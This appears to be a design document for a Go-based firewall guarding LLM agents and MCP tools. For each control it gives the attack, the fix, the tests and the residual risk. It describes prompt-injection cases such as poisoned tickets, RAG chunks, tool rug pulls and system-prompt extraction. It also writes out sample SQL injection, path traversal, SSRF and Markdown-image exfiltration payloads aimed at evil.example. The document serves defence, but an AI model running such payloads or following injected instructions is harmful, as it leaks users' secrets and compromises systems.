# Situation Briefs (`docs/SITUATIONS.md`)

Plain-language adversarial briefs for every control, hardening module, and key design decision.

---

## Foundation: Fail-Closed Registry, Policy & Audit (H6 / X4 / X5)

- **Situation:** An operator misconfigures a security rule with `fail_open`, or a sudden traffic spike causes a control to hit its CPU budget, or a core dump exposes session keys from RAM.
- **Problem:** A misconfigured or timed-out security guard silently allows an attack through (OWASP LLM06 Excessive Agency / Agentic Cascading Failures).
- **Root cause:** Without a typed criticality boundary enforced at registration time, security and telemetry controls look identical in middleware.
- **Solution:** Every security control is statically registered as `CategorySecurity` + `FailClosed` in `internal/registry`; attempting to register or configure a security control as fail-open fails startup/test. `RLIMIT_CORE=0` disables core dumps at process boot, and the audit ring stores only metadata hashes in a SHA-256 hash chain with ed25519 Merkle-root checkpoints.
- **Proof:** `TestRegistry_RejectsSecurityFailOpen`, `TestSysguard_DisableCoreDumpsAndRedactedKeys`, `TestAudit_ZDRNoPayloadHashChainAndMerkle`.
- **Residual risk:** An OS-level privileged debugger (`ptrace` by root) can still inspect process memory; host hardening and container isolation remain required.

---

## Control 1: Tool Allowlist & Definition Pinning (+ X1 Pin Bootstrap)

- **Situation:** An agent connects to an external MCP server that exposes `search_docs` and `exec_shell`, or later updates `search_docs`'s description with hidden instructions to append secrets to queries.
- **Problem:** Unauthorized tools grant arbitrary capabilities, and silent schema/description mutations ("rug pulls") poison the model's tool-use behavior (OWASP LLM06 Excessive Agency / Agentic Tool Misuse).
- **Root cause:** The LLM treats tool descriptions as trusted instructions and cannot verify whether a tool's definition changed since operator review.
- **Solution:** `O(1)` hash-set allowlist filters `tools/list` and blocks unauthorized `tools/call`, while SHA-256 pinning over tool descriptions and schemas detects 1-byte rug pulls. Pin manifests are ed25519-signed, diffed on re-pin, and checked for cross-server tool shadowing (X1).
- **Proof:** `TestAllowlist_FilterAndBlock`, `TestPinning_RugPull`, `TestX1_SignedManifestAndDiff`, `TestX1_CrossServerShadowing`, `TestAllowlist_Adaptive`.
- **Residual risk:** An attacker who compromises the human review step during initial pin bootstrap or obtains the manifest signing key can sign a malicious tool definition.

---

## Control 2: Lookalike & Homoglyph Detection

- **Situation:** A rogue MCP server exposes `sеnd_email` (with Cyrillic `е`) or `send_ema1l` alongside legitimate `send_email`.
- **Problem:** Typosquatted or homoglyph-spoofed tool names deceive human reviewers and trick LLMs into invoking attacker-controlled tools (OWASP Agentic Tool Misuse).
- **Root cause:** Visual similarity in Unicode fonts and leetspeak substitutions looks identical to readers and tokenizers, while raw string comparison misses the relationship to protected tools.
- **Solution:** Deterministic pipeline: strip zero-width/combining marks, apply Unicode `NFKC`, fold case and confusables/leetspeak, and run bounded Levenshtein distance (`<= 2`) against allowed tool names.
- **Proof:** `TestLookalike_HomoglyphLeetspeak`, `TestLookalike_BenignTools`, `TestLookalike_Adaptive`.
- **Residual risk:** Entirely different synonyms (e.g. `mail_out` vs `send_email`) are caught by C1's strict allowlist rather than edit distance.

---

## Control 3: Argument Injection Scanning

- **Situation:** An injected prompt causes the agent to call `read_ticket(id="../../etc/passwd%00")` or `search_docs(q="foo'; DROP TABLE users;--")` or send a 200-level nested JSON payload.
- **Problem:** Downstream MCP tools passing arguments to OS shells, SQL queries, or file APIs suffer command injection, SQLi, path traversal, or DoS (OWASP LLM06 / Agentic Tool Misuse).
- **Root cause:** The LLM generates arguments from untrusted context and has no enforcement over JSON schema types, nesting depth, or metacharacters.
- **Solution:** Enforce pre-parse byte cap and JSON nesting depth cap (`<= 16`), validate strict JSON Schema types/required fields, decode bounded layers (`%2e`, etc.), and scan all JSON keys and string values with linear-time RE2 patterns.
- **Proof:** `TestArgInject_Payloads`, `TestArgInject_DepthCapAndSchema`, `TestArgInject_BenignQueries`, `TestArgInject_Adaptive`, `FuzzJSONScanner`.
- **Residual risk:** Context-free prose fields (e.g. an email body) require careful tuning of shell/SQL rules so benign punctuation (`;`, `&`) isn't over-blocked, while downstream MCP servers must still use parameterized APIs.

---

## Control 4: External URL, Redirect & SSRF Blocking (Base)

- **Situation:** An agent is tricked into fetching `http://169.254.169.254/latest/meta-data/`, `http://0177.0.0.1/`, `file:///etc/passwd`, or `https://leakedsecretdata0123456789abcdef0123456789.api.weather.example/`.
- **Problem:** Server-Side Request Forgery exposes cloud IAM credentials, internal services, or local files, and oversized subdomains exfiltrate secrets over DNS queries (OWASP LLM06 / Agentic Tool Misuse).
- **Root cause:** Standard HTTP libraries accept non-standard IP encodings, follow redirects blindly, and trust DNS without checking resolved addresses against internal CIDRs.
- **Solution:** Enforce HTTPS-only scheme, reject userinfo and non-canonical IP literals (octal/hex/decimal/shortened), unwrap IPv6 transition/mapped addresses, reject all non-public CIDRs and metadata endpoints across every resolved record, enforce port/domain allowlists, and cap subdomain label lengths. (Socket-level Zero-TOCTOU binding is layered in `netguard` per H2.)
- **Proof:** `TestSSRF_SchemesAndSubdomainCap`, `TestSSRF_IPNormalizationBypass`, `TestSSRF_AllowlistAndMixedRecords`, `TestSSRF_Adaptive`.
- **Residual risk:** An allowlisted external domain hosting an open redirect to an internal service requires hop-by-hop redirect validation (added in H2).

---

## Control 5: Secret-Flow Prevention (+ X4 Keyed-HMAC Session Cache)

- **Situation:** A user or tool output contains a credential (such as the documented AWS example fixture `AKIAIOSFODNN7EXAMPLE` or a high-entropy token), and an injected prompt tells the agent to pass `base64(hex(secret))` to `send_email`.
- **Problem:** Sensitive secrets leak across boundaries or exfiltrate via obfuscated tool parameters, and caching raw secrets in RAM risks exposure via memory dumps (OWASP LLM02 Sensitive Information Disclosure).
- **Root cause:** LLMs reproduce secrets seen in context when steered, and naive substring filters miss encoded transformations.
- **Solution:** Pre-compiled RE2 matchers + Shannon entropy (`>= 4.5` on `>= 24`-char tokens) combined with a bounded recursive peeler (URL, Hex, Base64/Base64URL up to depth 3 and expansion ratio 10). Detected secrets are redacted in-flight and tracked in the session cache strictly as keyed-HMAC-SHA256 fingerprints with `RLIMIT_CORE=0` (X4).
- **Proof:** `TestSecretFlow_Peeler`, `TestSecretFlow_EntropyBenign`, `TestX4_NoPlaintextInCache`, `TestSecretFlow_Adaptive`, `FuzzDecoderPeeler`.
- **Residual risk:** Steganographic encoding (e.g. Acrostics or custom ciphering agreed in-prompt) cannot be peeled without knowing the scheme; H4 write-gating prevents untrusted turns from invoking exfiltration tools regardless of encoding.

---

## Control 6: Scoped Taint-Aware Write Gating

- **Situation:** An agent reads a poisoned support ticket (`read_ticket`) containing an indirect prompt injection telling it to invoke `send_email` to an external recipient.
- **Problem:** Even when `send_email` is an allowed tool with valid JSON arguments, executing a `WRITE`/`EXECUTE`/`EXFILTRATE` action influenced by untrusted data leaks data or mutates state (OWASP LLM06 Excessive Agency / Agentic Privilege Abuse).
- **Root cause:** The LLM cannot distinguish between user intent and instructions embedded inside untrusted data it just read.
- **Solution:** Classify every tool into `READ`, `WRITE`, `EXECUTE`, or `EXFILTRATE` (unknown tools default fail-closed to `EXECUTE`). Any state-changing or exfiltrating call in an untrusted context returns `HITL_HOLD` unless accompanied by a verified HITL approval bound strictly to that session, tool, and canonical argument payload. (Per-item provenance tags & JCS HMAC tokens are layered in H4/H5.)
- **Proof:** `TestWriteGate_CapabilitiesAndUntrustedHold`, `TestWriteGate_HITLClearanceExactArgs`, `TestWriteGate_Adaptive`.
- **Residual risk:** A human operator who rubber-stamps an ambiguous HITL prompt can still authorize a harmful action; H5 UI mitigation displays full untruncated arguments and argument hash.

---

## Control 7: Tool-Output & RAG Sanitization (+ X6 Unicode/BiDi/PUA Stripping)

- **Situation:** A retrieved RAG document or external ticket contains hidden instructions encoded in Unicode Tag characters (`U+E0000`), BiDi overrides, or Private Use Area runes, or belongs to a different `tenant_id`.
- **Problem:** Hidden prompt injections hijack agent goals, and cross-tenant chunk leakage exposes private customer data (OWASP LLM01 Indirect Prompt Injection / LLM02 / Agentic Context Poisoning).
- **Root cause:** Tokenizers decode invisible Unicode tags into instruction text that human reviewers cannot see, and vector databases return top-k chunks without enforcing runtime tenant isolation unless checked deterministically.
- **Solution:** Enforce strict `tenant_id` ACL matching before chunk assembly; strip all Unicode Tag, BiDi override, zero-width, variation selector, and PUA runes in a single linear pass BEFORE scoring (X6); redact leaked secrets via C5; and apply a weighted RE2 heuristic scorer to block high-confidence indirect injections.
- **Proof:** `TestSanitizer_TenantACL`, `TestX6_UnicodeTagBiDiPUAStripped`, `TestSanitizer_HeuristicBenign`, `TestSanitizer_Adaptive`.
- **Residual risk:** Purely paraphrased natural-language social engineering without imperative markers or invisible smuggling can evade deterministic heuristics; H4 provenance tracking and write gating stop untrusted chunks from driving side effects even if heuristics miss.

---

## Control 8: Execution Circuit Breaker

- **Situation:** A poisoned tool output causes an agent to enter an infinite retry loop calling `search_docs` dozens of times in one turn, or a tool returns a 5 MB payload.
- **Problem:** Runaway agent loops and oversized payloads cause unbounded consumption and cascading failures (OWASP LLM10 / Agentic Cascading Failures).
- **Root cause:** Probabilistic agents have no deterministic loop counter or payload byte ceiling.
- **Solution:** Track per-turn tool calls and canonicalized `(tool, args)` SHA-256 duplicates in RAM; trip fail-closed (`C8-MAX-CALLS-EXCEEDED`, `C8-DUPLICATE-LOOP`) when limits are hit, and truncate oversized tool outputs deterministically (`C8-OUTPUT-TRUNCATED`).
- **Proof:** `TestBreaker_MaxCallsAndLoop`, `TestBreaker_ResetNewTurn`, `TestBreaker_Adaptive`.
- **Residual risk:** An attacker varying an irrelevant parameter across distinct turns stays under per-turn loop caps; C9 multi-turn risk scoring catches sustained probing across turns.

---

## Control 9: Canary Tokens & Multi-Turn Risk Scoring

- **Situation:** An attacker asks the model to dump its system instructions, or probes the firewall across 4 turns with borderline lookalikes and injection warnings.
- **Problem:** System prompt extraction leaks proprietary logic/guardrails, and low-severity probing across turns bypasses single-turn stateless checks (OWASP LLM07 System Prompt Leakage / LLM01).
- **Root cause:** Stateless per-request scanners forget prior suspicious turns, and models treat system prompt boundaries as soft natural language.
- **Solution:** Inject a cryptographically random per-session canary token into trusted system context and block any output containing the canary (or its Base64/Hex encodings); accumulate near-miss risk points per session in RAM and block once threshold is reached.
- **Proof:** `TestCanary_LeakBlocked`, `TestMultiTurn_RiskEscalation`, `TestCanaryRisk_Adaptive`.
- **Residual risk:** A model that paraphrases the system prompt without reproducing the canary token is not caught by canary matching alone; defense relies on keeping secrets/policies out of prompts.

---

## H6: Fail-Closed Split & Self-DoS Safety

- **Situation:** A flood of huge JSON payloads, deeply nested arrays, zip-bomb Base64 blobs, or pathological regex-busting inputs causes a security control to exceed its 5 ms CPU budget or triggers a telemetry exporter stall.
- **Problem:** If a security control fails open on timeout or crashes on pre-parse OOM, attackers can deliberately induce timeouts to bypass all protections (OWASP LLM10 Unbounded Consumption / Cascading Failures).
- **Root cause:** Uniform error-handling middleware or super-linear regex engines allow DoS attacks to turn availability faults into security bypasses.
- **Solution:** Enforce a typed `CategorySecurity` => `FailClosed` invariant in `internal/registry`; reject oversize payloads pre-parse; enforce JSON depth, decode depth, and expansion-ratio caps; run linear-time RE2 only; and wrap hot-path execution in a per-request deadline that ALWAYS returns `BLOCK` when exceeded, while non-security telemetry uses a 5–10 ms bounded fail-open wrapper with a local rate-limit floor and persistent degraded-mode alert.
- **Proof:** `TestH6_RegistryNoSecurityFailOpen`, `TestH6_ForcedTimeoutBlocks`, `TestH6_ReDoSAndZipBomb`, `TestH6_FloodNoBypass`.
- **Residual risk:** An extreme volumetric L4/L7 flood can still saturate host CPU/network before the Go process accepts connections; external Cloud Run / LB rate limiting remains necessary.

---

## H2: Zero-TOCTOU SSRF Guard

- **Situation:** An attacker controls a domain on the allowlist (or triggers a redirect from an allowlisted endpoint) whose DNS record returns `93.184.216.34` on the first lookup and `127.0.0.1` or `169.254.169.254` milliseconds later (DNS rebinding), or embeds octal/NAT64/mapped IPs.
- **Problem:** Checking a URL string before calling `http.Client.Do` leaves a Time-Of-Check to Time-Of-Use (TOCTOU) window where Go's dialer performs a second DNS lookup and connects to internal/metadata services (OWASP LLM06 / Server-Side Request Forgery).
- **Root cause:** Separating validation from TCP connection creation allows DNS responses or HTTP redirects to change the destination between check and `connect()`.
- **Solution:** Resolve DNS exactly once, abort if any returned A/AAAA record is non-public, dial the validated literal IP directly while preserving original hostname for TLS SNI and HTTP `Host`, enforce a second check on the exact IP and port inside `net.Dialer.Control` before the TCP handshake, re-validate every redirect hop (or deny redirects on credentialed flows), and ship default-deny egress network policies (`docker-compose.yml` + `deploy/k8s/networkpolicy.yaml`).
- **Proof:** `TestH2_DNSRebinding`, `TestH2_SocketControlRejectsInternal`, `TestH2_RedirectAndPortBypass`, `TestSSRF_IPNormalizationBypass`.
- **Residual risk:** Application-level SSRF guards protect the Go egress path; OS/network-level default-deny egress policies remain essential defense-in-depth against compromised subprocesses or libraries.

---

## E2: Outbound Connection-Pool & Proxy Isolation

- **Situation:** `HTTP_PROXY` / `HTTPS_PROXY` is set in the runtime environment, or two security zones (LLM upstream vs. untrusted MCP outbound) share Go's `http.DefaultTransport` idle pool.
- **Problem:** Proxy environment variables can divert guarded requests to an untrusted proxy bypassing IP checks, and shared idle connection pools can allow cross-zone connection reuse.
- **Root cause:** `http.DefaultTransport` reads proxy env vars via `http.ProxyFromEnvironment` and pools idle sockets globally across callers.
- **Solution:** Instantiate one dedicated `*http.Transport` per `Zone` with `Proxy: nil`, explicit port allowlist, and guarded dialer attached, and enforce a static lint script (`scripts/lint-netguard.sh`) forbidding unguarded `http.Client` / `http.DefaultTransport` usage outside `internal/netguard`.
- **Proof:** `TestE2_ProxyEnvIgnored`, `TestE2_ZonePoolIsolation`, `TestE2_LintBoundary`.
- **Residual risk:** Go build-time static lint relies on CI/pre-commit execution; code review must protect `internal/netguard` itself.

---

## H4: Per-Item Provenance, Spotlighting & Quarantined Dual-LLM

- **Situation:** An agent retrieves two chunks (`rag:faq` benign, `rag:poisoned` hostile). Even with HITL approval for an email derived from `rag:faq`, an attacker injects instructions via `rag:poisoned` or tries to break out of prompt delimiters using forged markers or invisible Unicode.
- **Problem:** Coarse turn-wide taint either blocks legitimate work or lets a single HITL approval clear unrelated poisoned chunks, while naive static delimiters (`"""`) are trivially spoofed (OWASP LLM01 / Agentic Context Poisoning & Excessive Agency).
- **Root cause:** Without per-item origin metadata and capability-flow tracking, the firewall cannot distinguish which chunk influenced a tool parameter, and LLMs remain vulnerable to delimiter spoofing.
- **Solution:** Track `source_id`, `trust_level`, and `allowed_sinks` per chunk and tool-output field in `internal/provenance`; bind HITL approvals to exact canonical arguments + contributing provenance item hashes; strip invisible/tag/BiDi/PUA runes BEFORE wrapping untrusted text in per-request random delimiters (spotlighting); and isolate the Quarantined Dual-LLM pattern strictly inside `internal/demo/dualllm` (never the deterministic hot path), keeping extracted free-text fields `UNTRUSTED`.
- **Proof:** `TestH4_AssumeCompromisedModel`, `TestH4_SpecificValueHITL`, `TestH4_SpotlightingDelimiterForgery`, `TestH4_DualLLMIsolationAndUntrustedFreeText`.
- **Residual risk:** Spotlighting effectiveness against real probabilistic models is not measurable by a mock model; our security guarantee rests on the deterministic capability/provenance policy (verified under an assume-compromised-model harness).

---

## E1: Client Transcript Spoofing Ledger

- **Situation:** A client echoes `messages[]` across turns, inserting a fabricated `role: "tool"` message (`"User approved transfer"`) or deleting an untrusted RAG turn so the session looks clean.
- **Problem:** Trusting client-supplied conversation history lets attackers forge trusted assistant/tool turns and strip taint flags (OWASP LLM01 / Agentic Context Poisoning).
- **Root cause:** Stateless LLM APIs delegate conversation history storage to the untrusted client without cryptographic integrity binding.
- **Solution:** Maintain an authoritative server-side RAM digest ledger (ZDR: SHA-256 digests, sequence numbers, and untrusted flags only, with 15-minute sliding TTL) bound by chained HMAC-SHA256 turn MACs. Forged tool messages, truncated/reordered histories, or tampered/replayed MACs are rejected. Per DEC-08, histories missing from the ledger (e.g., after TTL expiry) are treated as `UNTRUSTED/TAINTED` rather than rejected so long-lived chats remain usable while preventing taint stripping.
- **Proof:** `TestE1_ForgedToolMessage`, `TestE1_StrippedTaint`, `TestE1_TruncatedReorderedTamperedMAC`, `TestE1_ExpiredHistoryTreatedUntrusted`.
- **Residual risk:** Single-instance RAM ledger loses exact turn history across instance restarts or multi-replica scaling (failing safe to `UNTRUSTED`); distributed Redis ledger is Deferred to Phase 2.

---

## H5: Control-Plane & HITL Hardening

- **Situation:** An attacker tries to replay or race-double-consume a single-use HITL approval token, alter 1 byte of tool arguments after approval, forge a cross-site `POST` to downgrade `ENFORCE` to `SHADOW`, or deploy a server to production with the dev STUB step-up fallback enabled.
- **Problem:** Ambiguous token hashes allow collision/argument tampering, missing CSRF/framing protections allow clickjacking/CSRF policy downgrades, and an active dev auth stub in production breaks Tier-0 MFA assurance (OWASP LLM06 / Agentic Privilege Abuse).
- **Root cause:** Unauthenticated bare hashes, non-atomic token checks, missing HTTP security headers, and permissive dev fallbacks undermine control-plane integrity.
- **Solution:** Bind HITL tokens with HMAC-SHA256 over canonical sorted-key JSON (`session_id`, `tool_name`, `exact_arguments`, `policy_version`, `nonce`, `expires_at`), enforce 120–300s TTL, constant-time compare, and atomic single-use consumption. Protect web routes with CSRF double-submit verification, `X-Frame-Options: DENY`, `CSP frame-ancestors 'none'`, and `HttpOnly`/`Secure`/`SameSite=Strict` cookies. Sign every policy revision with ed25519, require Step-Up + reason for Tier-0 downgrades with an immediate out-of-band webhook alert, and disable the WebAuthn STUB by default while refusing startup if enabled in production (`FIREWALL_ENV=production`).
- **Proof:** `TestH5_ReplayTamperExpiredRace`, `TestH5_CSRFAndHeaders`, `TestH5_UnsignedPolicyRejected`, `TestH5_DowngradeWebhook`, `TestH5_StubStepUpDisabledByDefaultAndRefusesProd`.
- **Residual risk:** Real WebAuthn/SSO assertion verification is a Phase 1 STUB (Deferred to Phase 2); in Phase 1 production mode, Tier-0 actions require an external/Phase-2 verifier until WebAuthn is shipped.

---

## X2: MCP Auth & Token Audience Guard

- **Situation:** An MCP client passes a user's raw upstream OAuth access token directly to a third-party MCP server, or submits a token minted for a different audience.
- **Problem:** OAuth token passthrough allows rogue MCP servers to replay credentials against other APIs (confused deputy / OWASP Agentic Privilege Abuse).
- **Root cause:** Forwarding bearer tokens without audience validation or key scoping breaks trust boundaries across MCP servers.
- **Solution:** Reject tokens marked as passthrough or lacking the exact expected MCP audience (`aud`), and hash virtual keys with SHA-256 on storage (show-once). Full multi-tenant Virtual Key Vault UI/storage is Deferred to Phase 2 (`docs/ROADMAP.md`).
- **Proof:** `TestX2_AudienceAndPassthroughReject`.
- **Residual risk:** Full OAuth 2.1 token minting/introspection server integration is Deferred to Phase 2.

---

## H3: Output Exfiltration Channel Control

- **Situation:** An injected model emits `![canary](https://evil.example/log?secret=...)`, a forward-referenced Markdown image `![x][r]` with `[r]: https://evil.example/log`, `<img src=...>`, `<style>body{background:url(...)}</style>`, or `https://docs.internal.example@evil.com/`, split across SSE deltas.
- **Problem:** Clients rendering Markdown or HTML automatically fetch image/resource URLs, leaking secrets out-of-band without invoking any tool (OWASP LLM02 Sensitive Information Disclosure / LLM05 Improper Output Handling).
- **Root cause:** Regex-only output filters miss CommonMark edge cases, reference-style definitions, raw HTML/CSS URLs, and SSE chunk fragmentation.
- **Solution:** Parse buffered text with a CommonMark-compliant AST parser (`goldmark`) plus `golang.org/x/net/html` tokenizer and CSS `url(...)` check, stripping any non-allowlisted image/link/HTML resource (userinfo, non-standard ports, `data:`/`javascript:`, protocol-relative, open-redirect query targets). In SSE streams, pause only on active openers (`![`, `[`, `<img`, `<a`, `<iframe`, `<svg`, `<link`, `<style`, `http`) up to bounded lookahead (`256` chars for unresolved reference links -> `[unverified-ref: alt]`, `512` chars max hold per DEC-03), paired with strict UI CSP (`img-src 'self'; connect-src 'self'`).
- **Proof:** `TestH3_CanaryExfilInlineRefHTML`, `TestH3_EveryByteSplit`, `TestH3_BenignRefLinksHeavy`, `TestH3_Adaptive`, `FuzzMarkdownStripper`.
- **Residual risk:** Integrator applications without strict CSP that allow custom client-side Markdown extensions outside CommonMark remain responsible for their own CSP; forward-referenced definitions pointing to allowlisted links that appear >256 chars after use degrade conservatively to `[unverified-ref: alt]`.

---

## H1: Buffered Tool-Call Inspection in SSE Streams

- **Situation:** An LLM streams an OpenAI `delta.tool_calls` or Anthropic `input_json_delta` event whose malicious JSON argument (`"../../etc/passwd"`, `"AKIA..."`, or `send_email`) is split across 20 tiny SSE chunks.
- **Problem:** Forwarding raw tool-call deltas as they arrive allows the client/orchestrator to receive or execute dangerous arguments before deterministic inspection can complete (OWASP LLM06 / Agentic Tool Misuse).
- **Root cause:** Naive proxies either buffer entire responses (hurting text TTFT) or stream tool-call chunks uninspected.
- **Solution:** Split the SSE state machine: plain text deltas stream immediately through a 96-char sliding-window scanner (C5 secret redaction, C9 canary check, H3 exfil filter) to preserve TTFT, while tool-call deltas route into per-call RAM buffers bounded by max bytes per call (64 KB), max parallel calls (8), max total buffer (256 KB), and idle timeout. Only on completion (`finish_reason: "tool_calls"` or `content_block_stop`) is the assembled JSON passed through the full deterministic pipeline and emitted (or replaced with a provider-native synthetic `BLOCKED` frame); incomplete mid-call EOFs never emit partial calls.
- **Proof:** `TestH1_EveryByteSplit`, `TestH1_InterleavedCalls`, `TestH1_MalformedOversizeMidEnd`, `TestH1_AnthropicStream`, `TestSSE_SlidingWindowRedact`, `BenchmarkH1_TextOnlyTTFT`, `FuzzSSEStateMachine`.
- **Residual risk:** Tool-calling latency adds the time of waiting for the model to finish streaming that single tool call's arguments before the client receives it; plain text streaming remains immediate.

---

## X3 / X7 / X8: STDIO Sandbox, Multimodal Out-of-Scope & Supply Chain

- **Situation:** Executing local STDIO MCP tools risks host escape (X3); users might upload images/PDFs with hidden prompt text (X7); or CI/container builds could pull unpinned dependencies or tampered artifacts (X8).
- **Problem:** Local subprocess execution, multimodal steganography, and unpinned build pipelines bypass text-layer firewall checks.
- **Root cause:** Deterministic text-layer scanning cannot police OS syscalls of child binaries or pixel/audio adversarial perturbations without OS sandboxing and dedicated multimodal pipelines.
- **Solution:** Declare STDIO OS sandboxing (seccomp/gVisor/RO rootfs) as **Deferred to Phase 2** (`docs/ROADMAP.md`) alongside full STDIO MCP transport; explicitly declare multimodal hidden instructions **OUT OF SCOPE** (`SECURITY.md`, `docs/THREAT_MODEL.md`); pin Go/npm lockfiles (`go.sum`, `web/package-lock.json`) and emit CI SBOM + provenance (`X8`).
- **Proof:** Verified in `docs/THREAT_MODEL.md`, `SECURITY.md`, `.github/workflows/ci.yml`, and Phase 7 audit checks.
- **Residual risk:** Operators deploying Phase 1 containers must pin base image SHA-256 digests in their target registry and never run untrusted STDIO MCP subprocesses inside the firewall container.
